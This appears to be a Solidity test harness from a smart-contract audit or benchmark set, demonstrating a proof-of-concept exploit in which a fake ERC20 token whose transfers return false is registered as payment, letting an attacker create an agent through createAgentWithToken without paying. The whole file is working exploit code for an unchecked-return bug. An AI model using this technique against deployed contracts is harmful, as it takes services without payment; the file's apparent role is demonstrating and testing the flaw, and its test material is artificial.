// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract FalseReturnToken_9015_L00_r1 {
    function totalSupply() external pure returns (uint256) { return 0; }
    function balanceOf(address) external pure returns (uint256) { return 0; }
    function allowance(address, address) external pure returns (uint256) { return 0; }
    function transfer(address, uint256) external pure returns (bool) { return false; }
    function approve(address, uint256) external pure returns (bool) { return true; }
    function transferFrom(address, address, uint256) external pure returns (bool) { return false; }
}

contract Exploit_9015_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        FalseReturnToken_9015_L00_r1 badToken = new FalseReturnToken_9015_L00_r1();
        blueprint.addPaymentAddress(address(badToken));
        blueprint.setCreateAgentTokenCost(address(badToken), 100e18);

        uint256 pk = 0xA11CE;
        address attacker = vm.addr(pk);
        _attacker(attacker);

        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithToken(
            projectId,
            "base64Proposal",
            address(0),
            "https://server",
            address(badToken)
        );

        assertTrue(requestID != bytes32(0), "agent created without payment");
    }
}
